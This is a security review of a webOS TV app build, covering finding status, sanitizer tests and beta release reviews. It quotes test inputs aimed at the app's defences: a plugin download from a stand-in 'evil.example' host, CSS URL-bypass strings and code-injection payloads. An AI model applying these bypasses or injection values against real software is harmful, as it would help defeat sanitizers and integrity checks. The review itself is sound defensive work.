| SEC-1 | **FIXED** | `canonicalUrl` + `findRegistryEntry` now compare the full https URL (fragment ignored). `download()` and `checkUpdate()` pass the full URL (`modManager.ts`). `poc2`: the same basename on `evil.example` gives `inRegistry:false`. The exact registry URL gives `true`, and a `#frag` is ignored. The same URL with a different query gives `false`. |
| SEC-2 | **FIXED** | `UpdateInfo.verified` is true only when the bytes came from the registry's own URL (`registryInfo(installed.updateUrl)`). `modsui.ts` uses `notRegistry = !u.verified`, and the non-warning dialog now has `focusButton: 1` (Cancel). `poc2`: an update from a foreign `updateUrl` claiming the registry version 2.0.0 gives `verified:false, inRegistry:false`. An update served from the registry URL gives `verified:true`. |
| SEC-3 | **FIXED (API surface)**, residual SEC-17/18 | `window.EnhancedTV.core` is now a frozen read-only facade (`core/index.ts`). `mods` has only `ready/list/get/isInstalled/fetchRegistry/enabledPlugins/currentTheme`, and `prefs` has only `get/getBool`. There is no `net`, `updater`, `install`, `applyUpdate`, `grantConsent`, `uninstall`, `setPluginEnabled`, `setCurrentTheme` or `prefs.set`. The real `mm` and the `issued`/`grants` WeakMaps are closure-private. `install` and `applyUpdate` need a grant minted by `grantConsent(target)`. `poc2` shows refusal without a grant, with a forged `{__etvConsent:true}`, for a cloned/forged PendingMod or UpdateInfo, with a grant made for another object, on a second use (single-use), and `grantConsent` on a non-issued object. The pending and update objects are frozen, and the hash is re-checked at consume time. Reachability review: no object in the facade or in `window.StremioEnhancedAPI` holds a reference to `mm`, and no facade function calls anything with `this === mm`. A page script that monkey-patches built-ins (`WeakMap.prototype`, `Object.freeze`) after boot could observe the WeakMaps or a grant, but it still has no `mm` to call, and a grant is bound to its target and single-use. The UI module's `coreRef` is module-private. |
| SEC-4 | **FIXED** | Dialogs live in a shadow root with inline `!important` host styles and top-layer `<dialog>`. Theme CSS is sanitized and the CSP is narrowed (see the font section below). |
| SEC-5 | **FIXED** | `net.ts` decodes with `{fatal:true, ignoreBOM:true}`. `codeText()` checks that the service/direct hash equals `sha256(utf8(text))` (this rejects invalid UTF-8), strips the BOM, and then hashes, shows, stores and executes that one string (`PendingMod.sha256`; `install` stores `p.sha256`). `poc2`: a BOM file's shown hash equals the hash of the stored text, and an invalid-UTF-8 response is refused with `INVALID_METADATA`. Info: for a file that starts with a BOM, the displayed hash is of the BOM-stripped text and not the raw `sha256sum`. This is consistent and harmless. |
| SEC-6 | **FIXED** | `isBlockedIPv6` is now an allow-list (`2000::/3` only, minus `2001::/23`, `2001:db8::/32`, `3fff::/20`; 6to4 needs a public embedded IPv4). `192.88.99.0/24` is blocked. `ssrf.cjs`: 127/127 pass and the report-only "not blocked" list is now empty. `v6.cjs`: all 9 public global-unicast samples are allowed (Cloudflare, Google, `2a00::`, `2400:`, `2001:470::`, 6to4 with a public embedded address, and others). All 25 non-public forms are refused: `::`, `::1`, `::ffff:0:7f00:1`, mapped, `64:ff9b::` and `64:ff9b:1::`, `100::`, `2001::`, Teredo, `2001:10::`, `2001:db8::`, `3fff::`, ULA, link-local, multicast, 6to4 with a private embedded address, and so on. |
| SEC-7 | **PARTIAL** | `isCallerAllowed(message)` plus a `guard` in `index.js`: `message.applicationID` must equal the app id (or `id + ' '` / `id + '-'` forms). Unit-tested: `com.evil.app`, `com.webos.app.browser`, `...stremioenhancedtv.evil` and `...stremioenhancedtvevil` are refused, and the real id is accepted. Limits: a missing or empty `applicationID` is accepted (deliberate fail-open), and I could not verify on a TV whether webOS fills the field for web-app callers. So it is a best-effort filter, not a hard ACL. The residual risk is unchanged and low (public https text GET only, no LAN). |
| SEC-8 | **PARTIAL** | The per-render fetch is gone: `wireUpdate` only reads the cache. `checkUpdate` fetches only on a user-initiated "Check for updates" or, when the `checkForUpdatesOnStartup` pref is on, once per mod per session (cached in `updateChecks`). `poc2`: no fetch with the pref off, and a repeat call is cached. Residual: that pref defaults to `true`, so by default the TV still makes one unprompted fetch of each plugin and theme `updateUrl` about 12 s after start. There is still no host restriction, and a direct-fetch redirect to `http://LAN` still sends a blind GET. Same low impact as before and upstream parity. Suggest either defaulting the mod-update part of the startup check to off, or limiting `updateUrl` to the host of `installedFrom` plus the GitHub hosts. |
| SEC-9 | **FIXED** | `replaceNotice(prev, next)` (red warning with old and new URL and hash) is added to both the plugin consent and the theme confirm when the file name is already installed. Plugin default focus is still Cancel, and the theme confirm now has `focusButton: 1` (Cancel). |
| SEC-10 | **FIXED** | `RUST_IMAGE` is pinned by digest `rust:1.95@sha256:f49565f1...67c3` (matches the local image). `npm ci ... --ignore-scripts`. `tools/core/expected-wasm.sha256` (`17c3dd76...ce120`, equal to the current `.work-core` BUILD_INFO) is enforced on both the cache-hit and the fresh-build path, and a mismatch fails loudly. The cache key also covers the new image string. Residual (info): `rustup target add` still downloads the std component at build time (signature-checked by rustup). |

## Transpiler path (Sucrase 3.35.1)

- **Consent and hash cover the original.** `installWithConsent` and `pluginConsent` show `p.source` and `p.sha256`, and `install()` stores `p.source` and `p.sha256`. `loadPlugin` calls `prepareSource(mod.source)` at load, and only the derived string goes into the `<script>`. Nothing derived is ever passed to `store.putMod`. `transpiledView` is a read-only extra in "View Source". The output is deterministic for the same input and engine.
- **No eval path.** I bundled `transpile.ts` for chrome79 (509 KB). The only `eval(` text in it is a string literal in Sucrase's React-Refresh emitter (`__reactstandin__regenerateByEval`), which is emitted only when fast refresh is enabled. Here `transforms` is `[]`. With `transforms: []`, plain input is returned unchanged, and a plugin's own `eval("1")` is preserved as written. Modern syntax (`?.`, `??`, `#private`, static fields, `||=`, `&&=`, `??=`, `1_000`, optional catch binding) is lowered by prepending helper functions and rewriting tokens only.
- **`new Function` is compile-only.** `compiles(code)` calls `new Function(code)` and never invokes the result. `tt.cjs`: a top-level `pwned()` was not run, and four body-injection payloads (`}); pwned(); (function(){` and similar) did not run, because the engine parses the body on its own and throws. Even if an old engine allowed an injection, the only code that could run is the plugin the user already consented to execute, so it is not an escalation.
- **Polyfills** (`installApiPolyfills`): each is defined only `if (!proto[name])`, as non-enumerable, writable and configurable. They are static code with no input from plugins or the network (`Array/String.at`, `replaceAll`, `findLast(Index)`, `crypto.randomUUID` built on `getRandomValues`, `Object.hasOwn`, `AbortSignal.timeout`). They never override existing natives. They run in `installEarly`, before Stremio's scripts and before any plugin.
- **Can a malicious plugin make the output differ from what consent showed?** Only through a Sucrase-versus-V8 parser differential, which would have to be a tokenizer bug. Sucrase only rewrites tokens (it never touches string contents), and the original is shown next to a "transpiled for this TV" view. Plugins are arbitrary JS by design, so this adds no new power. Low residual, no finding.
- **Supply chain.**
  - `package.json` has `"sucrase": "3.35.1"` (exact). The lockfile pins it with `integrity`.
  - Only these ship in the bundle: `sucrase`, `@jridgewell/{gen-mapping,resolve-uri,sourcemap-codec,trace-mapping}`, `ts-interface-checker`, `lines-and-columns`.
  - `glob`, `commander`, `mz`, `pirates` and `tinyglobby` are installed but not bundled. They are used only by Sucrase's CLI and require-hook, and none has an install script.
  - `npm audit --omit=dev` shows no finding in Sucrase's tree. The 9 findings are the same `@webos-tools/cli` build-tool items as before.

## Font exception (`theme.ts`)

I tested 50 cases against the real code (`th.mjs`). Only `https:` URLs inside an `@font-face {...}` block whose parsed hostname is exactly `fonts.gstatic.com` or `cdn.jsdelivr.net` survive. The sanitizer works on the CSS-normalized text (comments removed, escapes decoded), which is what the browser tokenizer decodes, and it re-checks its own output, rejecting the whole theme if anything remote is left.

- **Neutralised to `url("data:,")`:**
  - userinfo (`fonts.gstatic.com@evil`, `fonts.gstatic.com:pw@evil`)
  - `fonts.gstatic.com.evil.example` and `evilfonts.gstatic.com`
  - backslash-scheme forms, `http:`, `//evil` (and also `//fonts.gstatic.com`)
  - the allowed host name appearing only in a query or fragment
  - any other host
  - any remote `url()` outside `@font-face`, or in another property of an `@font-face` block
  - `image-set(url())`, `cross-fade(url())`, `file:`, `blob:`, `ftp:`
  - uppercase `URL(` and newlines inside `url()`
- **Rejected as a whole theme:** escaped schemes or hosts, `@\69mport`, `image-set("remote")`, `src("remote")`, a comment-faked `@font-face` range, and a stray `@im/**/port`.
- **Kept, and correct:**
  - exact hosts and uppercase hosts
  - quoted URLs
  - percent-encoded dots and ideographic dots (the URL parser, like the browser, maps both to the allowed host)
  - `//` in the path
  - `data:` and relative URLs
  - an `@font-face` inside `@media`
  - a port (`fonts.gstatic.com:8443`), which the CSP then blocks because `font-src` has no port
- One "EVIL REMAINS" hit in my output (`url(https://evil.example\@fonts.gstatic.com/a)`) is a false alarm: CSS decodes `\@` to `@`, so the browser fetches `https://evil.example@fonts.gstatic.com/a`, whose host is `fonts.gstatic.com`.
- **Limited to `@font-face`:** yes, via `fontRanges` on the same text that is replaced.
- **CSP now:** `style-src 'self' file: 'unsafe-inline' blob: https://fonts.googleapis.com`, and `font-src 'self' file: data: https://fonts.gstatic.com https://cdn.jsdelivr.net`. The sanitizer strips every remote `@import`, so the Google Fonts stylesheet origin is allowed by the CSP but not reachable from a theme. `cdn.jsdelivr.net` can serve attacker-chosen bytes, but `font-src data:` already lets a theme embed any font bytes, so this adds no new surface, and the host cannot log requests for the attacker.
- **Compatibility note (info):** themes that use `@import url(https://fonts.googleapis.com/...)` now lose that import. Only the `@font-face` form still works.

## Top-layer dialogs (analysis only)

- **Why it is fine:**
  - `<dialog>.showModal()` makes the rest of the document inert natively on Chromium 79, so the `inert` attribute on `#app` (a no-op before Chromium 102) is no longer needed for that case.
  - Focus cannot leave the dialog, and stacked modals stack correctly in the top layer.
  - The host has inline `!important` styles (inline `!important` beats an author `!important`), and the dialog sits above any z-index a theme sets.
  - `activeEl()` and `realTarget()` look through the shadow boundary, so the key manager, spatial navigation and Enter-to-click still work.
- **Theme residual:** a theme can still hide everything, including the dialogs, with `html{display:none}` or `body{display:none}` (the host is a child of `<body>`). That blanks the whole app, so it is a denial of service and not a spoof.
- **Info, not a security issue:**
  - `cancel` is `preventDefault`-ed. On engines newer than 79 a double Escape can close a dialog natively while its stack entry stays. The Back key still resolves it through `cancelTopOverlay`.
  - Toasts that live in the same shadow root outside the `<dialog>` become inert while a modal is open.
  - The shadow root is `mode: 'open'`, which is fine: it is there to stop CSS, not scripts.
  - The `showModal` fallback to a plain overlay exists when the method is missing.

## New findings

- **SEC-17 - low - backend (`core/index.ts` facade, `modManager.ts` `fetchRegistry`/`list`/`get`):** the read-only facade returns the live internal objects. `mods.fetchRegistry()` returns the registry cache, and `mods.list()` and `mods.get()` return the cached `InstalledMod` objects. A running plugin can mutate them.
  - Proof (`poc3.mjs`): after mutating `reg.plugins[0].download` on the returned cache, a later `download('https://evil.example/e.plugin.js')` reports `inRegistry: true`. So the "In registry" badge can be forged by an already-running plugin.
  - It can also change another mod's in-memory `meta.updateUrl` or `source` for the current session.
  - It cannot persist code or install anything. A running plugin already has full power, so this is only a consent-badge integrity issue.
  - Fix: return deep copies, or deep-freeze the registry cache and the records before returning them.
- **SEC-18 - info - inherent (no owner):** the consent gate protects the API, not the storage. Any script that runs in the page can still write the IndexedDB `enhancedtv` database and `localStorage.enabledPlugins` directly, which persists code with no dialog. This is the same-origin trust boundary of the upstream plugin model and cannot be closed from inside the page. SEC-3's fix removes the convenient path and the accidental exposure, not a determined, already-approved plugin.
- **Info (no ID):** the startup update check still defaults to on (SEC-8), and the SEC-7 caller check is fail-open.

## Earlier info items

SEC-11 (path and e-mail in history): tester commit a0a8915 removed the local paths from the report. The history and the author e-mail remain, relevant only if the repo is shared. SEC-12 to SEC-16 are unchanged. For SEC-12, the CSP is now narrower on style and font, and the remaining exceptions (`unsafe-inline`, `unsafe-eval`, `connect-src *`) are justified as before.

## Owner summary for the re-check

| ID | Status | Owner of any remainder |
|---|---|---|
| SEC-1, 2, 4, 5, 6, 9, 10 | FIXED | none |
| SEC-3 | FIXED (API) | none (SEC-18 is inherent) |
| SEC-7 | PARTIAL | backend: verify on the TV whether `applicationID` is set, optionally fail closed |
| SEC-8 | PARTIAL | frontend/backend: default the mod-update part of the startup check off, or restrict hosts |
| SEC-17 | NEW, low | backend: return copies or frozen objects from the facade |
| SEC-18 | NEW, info | none |

## Beta.2 review

Scope: `git diff dbc5c78..HEAD -- src patches tools webos` (ab2ba1d to 3827798 and f1cba50 tests). Code review only, plus grep of `dist/app`. No browser was run. SPEC 9 supersedes §6.9: `openExternal` no longer launches anything (R-SB7 below).

### Verified (no finding)

- **Browser launch removed.** `platform.openExternal` always rejects with `EXTERNAL_BLOCKED`. The core default `EnhancedTV.openExternal` only dispatches `etv-external-blocked`. No `applicationManager` or `com.webos.app.browser` appears in `dist/app/enhanced-tv/*.js`. The stremio-web bundle has only `luna://com.webos.media` and `luna://com.webos.service.config`. `check-build` R-SB6 asserts this, and I confirmed it holds on the built output. The built P7 fallback has no `window.open`.
- **`window.open` lock.** `defineProperty` with `configurable:false, writable:false`, installed in `installEarly`, before stremio scripts. A plugin cannot redefine it, and no earlier captured reference can exist. `main.js` has no `window.open` call.
- **Anchors.** The capture listeners on `click` and `auxclick` use `composedPath`. They also see synthetic `dispatchEvent(new MouseEvent('click'))`, because `isTrusted` is not checked. Enter and middle-click go through the same path. `HTMLAnchorElement.prototype.click` covers detached anchors. `download`, `javascript:`, `data:`, `blob:`, `magnet:` and `intent:` are all blocked and routed to the notice.
- **Forms.** The submit listener, `submit()`, `requestSubmit()`, `formaction` and `formtarget` are all covered. The CSP also has `form-action 'none'`, `base-uri 'none'` and `frame-src` limited to YouTube.
- **`stremio://` deep links.** `ROUTE_RE` allows only 9 fixed route prefixes. `SAFE_PATH` is a character allow-list, with no `#` and no `<>"` or whitespace. Addon manifests go through `encodeURIComponent`. A crafted URL cannot inject a different route or markup.
- **Notice.** URL, text and warnings use `h(... text)`, which sets `textContent`. The only `innerHTML` is `staticHtml` for static icons. The QR is built with `createElementNS` and `setAttribute`. The path `d` string is numeric only. Text over 600 characters is cut. The QR is skipped over 1000 bytes. An encoder throw is caught. `noticeOpen` prevents stacking. `unwrapWarning` decodes once and accepts only `http(s)`.
- **Luna trace.** Entries hold only `{t, uri, method, ok, returnValue, errorCode}`. Parameters and payloads are never stored. Subscriptions are not traced. The ring buffer holds 30 entries and shows the last 10. The Diagnostics page is filled with `diag.textContent`.
- **Synthetic input.** `synthEscape` is not trusted input. A page script cannot set the `isSynthetic` flag, which is module-private. Back resolves to Escape or the `dismiss`, `backdrop` or Cancel control, never to a primary or confirm button. The loading-modal selector matches only its Cancel button.
- **Test assets.** `tests/reports/` and `tests/node_modules/` are ignored. `git log -p` over tests, src, tools, webos and the reports, grepped for mail domains, `authKey` values and `password` values, shows no secret values. The real-account test reads `~/.secrets` into memory only. It scrubs email, password, authKey and long tokens from every console line and report. It then scans the report files and deletes any that contain a secret. It stores only counts and hashes.
- **`qrcodegen.ts`.** The Nayuki MIT header is present with the upstream commit hash. It has no `eval`, `fetch` or `import()`. The MIT text is added to `THIRD_PARTY_NOTICES`.

### Findings

- **SEC-B2-1 - low - frontend (`src/ui/sandbox.ts`):** direct navigation is not intercepted. `location.href=`, `location.assign()`, `location.replace()` and `<meta http-equiv=refresh>` are not blocked. The CSP has no navigate-to control on Chromium 79.
  - Evidence in the stremio-web bundle: `window.location.href = D.player` (Downloads item, "play" button) and the router fallbacks `location.assign` and `location.replace` for redirects with a cross-origin `Location`.
  - Reaching this needs either a plugin or theme, which are already fully trusted (SEC-18), or the Downloads page. That page needs the streaming server, which the TV does not have.
  - Fix: patch the Downloads `location.href=D.player` call to `EnhancedTV.openExternal`. Record the rest as an accepted residual.
- **SEC-B2-2 - low - frontend (`sandbox.ts`):** `SVGAElement` (`<a>` inside SVG) and `HTMLAreaElement` are not matched by `anchorFromEvent`, which uses `instanceof HTMLAnchorElement`.
  - Stremio does not use them. A plugin could.
  - Fix: also match `SVGAElement` (`href.baseVal`) and `HTMLAreaElement`.
- **SEC-B2-3 - low - frontend (`external.ts`):** a displayed URL can mislead.
  - The text is cut at 600 characters, but the QR encodes the full URL (up to 1000 bytes), so the text and QR can differ for long URLs.
  - The text is also shown raw, with no highlight of the host. It may contain userinfo (`good.example@evil.example`), IDN homoglyphs or bidi control characters.
  - Fix: show the host on its own line and strip bidi and control characters. Do not render a QR when the text is truncated, or say that it is truncated.
- **SEC-B2-4 - info - backend (`platform.ts`):** the trace stores `returnValue` and `errorCode` raw, so a hostile service could place a large or odd value there. Fix: coerce to boolean, or a number or short string.
- **SEC-B2-5 - info - tester (`tests/e2e/beta2-real.mjs`):** the committed file hard-codes the local Windows user path to the secrets file (the same class as SEC-11). Fix: use `os.homedir()` or an environment variable. Screenshots from the real account stay in the ignored `tests/reports`, so do not publish that folder.
- **Realistic residuals:**
  - A same-origin iframe created by a plugin has its own unlocked `window.open`.
  - A plugin can restore the prototype patches of `click`, `submit` and `requestSubmit`, because they are configurable.
  - The YouTube iframe has no `sandbox` attribute, but it is cross-origin and `frame-src` is limited to YouTube.
  - `isLunaFailure` follows the webOSTV and Enact rule. It treats `errorCode` 0 or "0" as success. Only media and config calls exist, so no security-relevant call can have its failure hidden.
  - `lastMainFocus`, `lastMenus` and `openers` keep at most a few element references and are reset on `hashchange`. This is not a meaningful leak.

### Verdict

**PASS with fixes.** Nothing blocks the beta.2 release. SEC-B2-1 to SEC-B2-3 are low and best fixed for the final 1.3.0. Plugin trust (SEC-18) remains the boundary.

## Beta.3 review

Scope (B3-8): `git diff 732d496..HEAD` (54ef4f4 spec; 4a3b8de..664c2a7 backend; 4e4e1ea and 970aec4 frontend; 07deaf1 tests; bd892b4 B3-BUG-1..5; 3b21111 README). I read the code, the patches and the build scripts, not the developers' summaries. Evidence beyond the source: `dist/app` and the IPK in `dist/ipk` (unpacked with a small ar parser, no install), the stremio-web 6.1.3 sources in `.work79` for `App.js onWindowFocus`, `useProfileLock.ts` and `ProfileSessionGate.tsx`, and a secret scanner (below). No build, no browser suite and no TV was used.

### Verified (no finding)

- **CSP is unchanged.** The `Content-Security-Policy` text in `patches/stremio-web/p9-index-html.patch` has the same md5 as at 732d496. The only P9 change is one added `<script src="enhanced-tv/early-core.js">` between `gate.js` and `enhanced-tv.js`. `check-build` asserts the order and exactly one tag. A Blob worker inherits the page CSP, and `worker-src ... blob:`, `connect-src * blob:` and `'wasm-unsafe-eval'` were already there, so no change is needed or made.
- **Early core, who can influence what.**
  - `src/core/early-core.ts` has no `eval`, `fetch`, `importScripts` or network URL (`check-build` greps for each of these and for the 8 KiB limit). The worker source is a constant string. The only interpolated values are `JSON.stringify(url)` and the numeric `__ETV_CORE_WASM_BYTES__`. `url` is `location.href` with `?` and `#` removed, plus `enhanced-tv/core.wasm`. The worker only ever posts to the page that created it, and no reference to it escapes the closure.
  - A compile cannot run twice. There is one `Worker` and one `settled` flag, which guards `onmessage`, `onerror` and `__etvCoreAbort`. P12 has its own `done` flag, so `finish()` runs once per `init` call. The 45 s timer calls `__etvCoreAbort`, which terminates the worker, before the inline fallback starts. Early compile and inline fallback therefore never run concurrently. The only overlap is a Module that is posted in the same tick as the timer. It is discarded, because `done` is already true.
  - Every failure resolves to `null` (inline WASM), never to an exception: no `__etvCoreModule`, a non-thenable, a rejection, a Module that fails `instanceof WebAssembly.Module`, or the timeout. `info.reason` is mapped through a fixed list.
  - The size check is exact (`byteLength === __ETV_CORE_WASM_BYTES__`). `assemble.mjs` and `check-build` check that the shipped `core.wasm` has the pinned sha256 and is byte-identical to the inline copy. I confirmed `dist/app/enhanced-tv/core.wasm` and the copy inside the IPK are both 17c3dd76...ce120, equal to `tools/core/expected-wasm.sha256`.
  - P13 is guarded: `_ref.wasmModule instanceof WebAssembly.Module ? {module_or_path: ...} : require(inline)`. The instanceof test runs inside the core worker, so a structured-clone lookalike is rejected. The build requires exactly one match.
- **Plugin trust is not meaningfully widened.** Plugins already read the account `authKey` from `localStorage` (SEC-18), so substituting the core module gives them nothing new. P12 captures `window.__etvCoreModule` when `init` is called, and plugins only start at the window `load` event, after `init` in the normal case (see SEC-B3-1 for the unlucky ordering). Themes are CSS only. `startupInfo()` is not affected by writes to `__etvEarly` (below).
- **Lifecycle.**
  - `platform.minimize()` only calls `deactivate()` when it exists, and never throws. `onChoose` runs synchronously inside the click or key handler, wrapped in try/catch, before the promise resolves.
  - The 1 s fallback is a plain `closeApp()`, the same action beta.2 had behind its Exit button. A plugin that fakes a Back key and a click on Leave gets what it could already get with `window.close()`. The facade does not expose `minimize`, `exit` or `startupInfo` (unit test AC-EX6a/b plus the `check-build` grep on `facade.ts`; I walked `makeReadOnlyFacade` and `platform` still has only `isWebOS` and `chromiumMajor`).
  - `webOSRelaunch`: `activate()` is called first, inside try/catch. `activate` only brings the app to the front. The link comes only from `e.detail` when it is an object (B3-BUG-4), through `linkFromParams` (string, at most 4096 characters, must look like `scheme:`). It then goes through `handleDeepLink` to `stremioRoute`, whose `ROUTE_RE` (9 fixed prefixes), `SAFE_PATH` and `encodeURIComponent` addon form are unchanged. A forged `webOSRelaunch` event from a plugin can at most open one of those routes, or the addons page with an install prompt that still needs the user's confirmation (SEC-13 unchanged). `launchParams` is no longer a fallback, so a stale link cannot be replayed.
  - Resume refresh: it needs a real `visibilityState === 'hidden'` for at least 30 s, a visible event, 1.5 s with no `window` `focus`, and 60 s since the last refresh. The visibility state cannot be forged, so the refresh cannot loop or flood. The five actions are the same actions, in the same order, as `onWindowFocus` in stremio-web 6.1.3 `App.js` (PullAddonsFromAPI, PullUserFromAPI, SyncLibraryWithAPI, PullNotifications, RemoteConfig Pull). Nothing is written beyond what Stremio does on focus, and each dispatch is wrapped in try/catch.
- **Profiles and PIN.**
  - `profiles.ts` only calls `focus()` and sets `tabindex="-1"` on tiles. It never types, clicks, submits or reads input values: `!i.value` is only a test for an empty digit field.
  - `pickTile` never prefers a `locked-` tile. The observer watches `childList` only, so setting `tabindex` does not retrigger it. Runs are throttled (50 ms) and capped by the 90 s boot limit.
  - The PIN screen is the stremio-web `ProfilePinGate`, which renders the picker instead of the app children, so `restoreFocus` cannot focus an element behind it.
  - `useProfileLock` re-evaluates the lock timeout on `visibilitychange` (`lastActivity = min(lastActivity, hiddenAt)`, then `tick()`), so minimizing with Leave does not extend an expired lock. Our `focus()` calls come 120 ms or more after that handler and run only after the app is visible again.
  - This relies on Stremio's behaviour. It is worth one manual check on the TV: set a short lock timeout, press Leave, wait past it, return, and expect the PIN screen.
- **Diagnostics.** `readStartupInfo()` copies only 8 numeric fields (finite and at least 0, rounded to integers, otherwise `null`), `path` and `reason` from fixed lists, and `domContentLoadedMs` from the navigation entry. It runs in try/catch and returns `Object.freeze(out)`. A plugin that writes anything into `window.__etvEarly` (strings, objects, getters) cannot change what the Diagnostics line shows beyond those fields. The line is rendered with `textContent`. `EnhancedTV.startupInfo` and `EnhancedTV.perf` exist only in the perf build (see below).
- **Release build (B3-BUG-1).** In `dist/app`, `etv.perf.flags`, `noEarlyCore`, `board-interactive` and `profiles-shown` do not occur, and there is no `EnhancedTV.perf` or `.startupInfo =` assignment. `flag()` is compiled to `function(e){return!1}`. `early-core.js` has no perf string. The perf build writes to `dist-perf/`, which is ignored. See SEC-B3-3 for the one leftover dead branch.
- **IPK contents** (`dist/ipk/io.unofficial.stremioenhancedtv_1.3.0_all.ipk`, 41 files). They are the app, the pinned `core.wasm`, `early-core.js`, `gate.js`, `enhanced-tv.js`, the stremio-web build, fonts, icons, `THIRD_PARTY_NOTICES.txt`, `appinfo.json` (`handlesRelaunch:true`) and the existing service (4 files). The `enhanced-tv` JS files in the IPK equal the files in `dist/app`. There are no maps, no `.work*`, no tests, no perf output, no `.env` and no secrets.
- **Notices.** The new fonts are covered: `PlusJakartaSans` carries the OFL 1.1 text and `TwemojiFlags` carries CC-BY 4.0 with its source. The notices also state "no addons, no content, no accounts or keys" and give the source repository. `core.wasm` is the same binary that was inlined in beta.2, and `@stremio/stremio-core-web@0.69.5 [MIT]` is listed. Rust crates inside the WASM are not itemized, as before (SEC-B3-7).
- **Secret handling in the test and perf tooling.**
  - `STREMIO_PROFILE_NAME` and `STREMIO_PROFILE_PIN` are read only in `loadProfileSecrets()` (`tools/perf/lib.mjs:241-255`), only from the file named by `ETV_SECRETS_FILE`. Only those two keys are kept. The PIN must match `^\d{1,12}$`. They are held in module variables.
  - They never go into argv or env, and no CDP expression embeds them. The name is compared in Node, and the PIN is sent only as `Input.dispatchKeyEvent` key events (`lib.mjs:306-310`, `sr11.mjs`).
  - The PIN is typed only after a PIN `INPUT` is focused within 2 s (B3-3 rule 4). Otherwise the status is `no-pin-focus` and nothing is typed.
  - Results, notes and logs hold statuses, booleans, counts and timings. Page exceptions (`evalJs`) cannot contain the PIN, because it is never inside an expression.
  - The state digest is computed in the page and only sha256 values and counts leave it. The addon-URL list is hashed without salt, but those URLs contain high-entropy tokens, so the hash cannot be reversed. The `djb2` fallback is 32 bits and cannot be inverted either.
  - The DRY run prints only device name and address from `ares-setup-device --list` and never the passphrase column.
  - One attempt: in `run-tv.mjs`, `pinAttempted` is set before the call, and a rejection also sets `pinStopped`. A second run in the same invocation is skipped even after an accepted PIN. A rejection (`pin-rejected`) stops the real-profile part. `full.mjs` and `tv2.mjs` call the flow exactly once per process. See SEC-B3-5 for the structural gap.
  - All five real PIN entries in `tools/perf/results` (full-1..4, tv2-board) show `accepted`, so the profile was never close to a lockout.
- **Scanner (key names only).**
  - Method: a script in the scratchpad loads every value of 6 or more characters from the maintainer's local secrets files (21 values; there is no profile name or PIN key in them), and tests `git log -p --all`, `git log -p 732d496..HEAD`, all 14 files in `tools/perf/results/` (tracked and untracked, JSON and logs), all 9 files in `tests/reports/`, `TEST_REPORT.md`, `SPEC.md`, `DEVIATIONS.md`, both READMEs and this file.
  - Result: no secret value occurs in any beta.3 commit diff, in any results or report file, or in any current document. The only hits are the maintainer's e-mail address keys, in pre-beta.2 private history (the commits that added and edited SECURITY_REVIEW.md, which quoted the e-mail) and as the commit author address. That is SEC-11, already recorded, and the beta.3 range adds nothing to it.
  - For the PIN and the profile name the scanner has nothing to match, so I checked the flow instead (above). The values' only readers are `loadProfileSecrets`, `selectConfiguredProfile*` and `diag-tiles.mjs`.
  - The results JSON values contain only perf mark names, plugin file names of the synthetic fixtures, hashes, counts, `focusBefore` class names with the hash suffix removed, and the engine string. There are no IP addresses in any result or log.
- **Source URL in the notices.** `https://github.com/jonathanmercutio2013/stremio-enhanced-webos` is now shipped in the IPK, which is intended for the source offer. The repository must be public and tagged before the IPK is given to anyone else.

### Findings

| ID | Severity | Where | Summary | Blocks release |
|---|---|---|---|---|
| SEC-B3-1 | low | `src/core/early-core.ts`, P12 | `window.__etvCoreModule`, `__etvCoreAbort` and `__etvEarly` are plain writable, configurable properties | no |
| SEC-B3-2 | info | P12 / P13 | Only a byte-length check at run time. No inline retry if the early Module fails to instantiate | no |
| SEC-B3-3 | info | release `enhanced-tv.js` | Dead transpile-cache branch (`etv.tc.`) stays in the release bundle. It is unreachable | no |
| SEC-B3-4 | info | `lifecycle.ts:105`, `platform.ts:140-148` | The two relaunch-link readers accept different key sets | no |
| SEC-B3-5 | low | `tests/tv/sr11.mjs`, `tools/perf/lib.mjs:283`, `tests/tv/tv2.mjs:72` | One-PIN-attempt is a per-caller convention, not enforced in the function that types the PIN | no |
| SEC-B3-6 | info | `tests/tv/diag-tiles.mjs:36-45` | The diagnostic prints properties of the secret name (length, match counts) | no |
| SEC-B3-7 | info | notices | Rust crates compiled into `core.wasm` are not listed individually | no |
| SEC-B3-8 | info | `tools/perf/run-tv.mjs`, `tests/tv/*` | The PIN travels over the TV's unencrypted CDP WebSocket on the LAN | no |

- **SEC-B3-1 - low - frontend/backend:** the three globals are assigned with `=` (`early-core.ts`: `win.__etvEarly = ...`, `win.__etvCoreModule = ...`, `win.__etvCoreAbort = ...`).
  - `P12` reads `__etvCoreModule` inside `init`, which normally runs before the window `load` event that starts plugins. On a slow TV, `load` could fire first, and then a plugin could replace the global with a promise of its own `WebAssembly.Module`. P13 would accept it, because it is a real Module, and the core worker would run that code.
  - Impact is limited: the same plugin can already read the `authKey` and every `localStorage` value, so this is a stronger form of SEC-18, not a new boundary. A plugin that calls `__etvCoreAbort()` only forces the inline fallback.
  - Fix (one line each, not blocking): define the three with `Object.defineProperty(win, name, { value, writable: false, configurable: false })`. `__etvEarly` can stay writable because `startupInfo()` is whitelisted.
- **SEC-B3-2 - info - backend:** `early-core` checks the size only, and the build pins the sha256. That is the same trust as `main.js`, which has no run-time integrity check either, so it is acceptable. If a valid early Module fails to instantiate in the core worker, `init` rejects and there is no retry with the inline WASM. This is an availability matter, not a security one. Optional fix: on an `init` rejection that used `wasmModule`, call `init` once more without it.
- **SEC-B3-3 - info - backend:** the release bundle keeps `Lt("transpileCache")&&t?"etv.tc."+t+"."+Dy():""` and a `localStorage.getItem(s)` that is dead code, since `Lt` returns `false`. The flags key itself is never read in release. If `flag` were ever made non-constant the branch could execute stored text, so remove it for cleanliness. Fix: wrap the cache block in `if (__ETV_PERF__ && ...)` so esbuild drops it, and extend the `check-build` grep to `etv.tc.`.
- **SEC-B3-4 - info - frontend:** `platform.ts` takes a link from top-level `url`, `contentTarget` and `target`. `lifecycle.ts` decides "has link" from `url`, `params.url` and `parameters.url`. The only effect of the mismatch is whether focus is restored. It cannot open anything. Fix: share one helper.
- **SEC-B3-5 - low - tester:** the rule "at most one PIN attempt" holds today because `run-tv.mjs` sets `pinAttempted`, and `full.mjs` and `tv2.mjs` call the flow once. `tv2.mjs` increments `pinAttempts` but never checks it, and `selectConfiguredProfileByName` itself has no guard. A future caller that loops could type a wrong PIN twice. Fix: a module-level `let attempted = false` in `sr11.mjs` and `lib.mjs` that makes a second call return `{status:'skipped'}`.
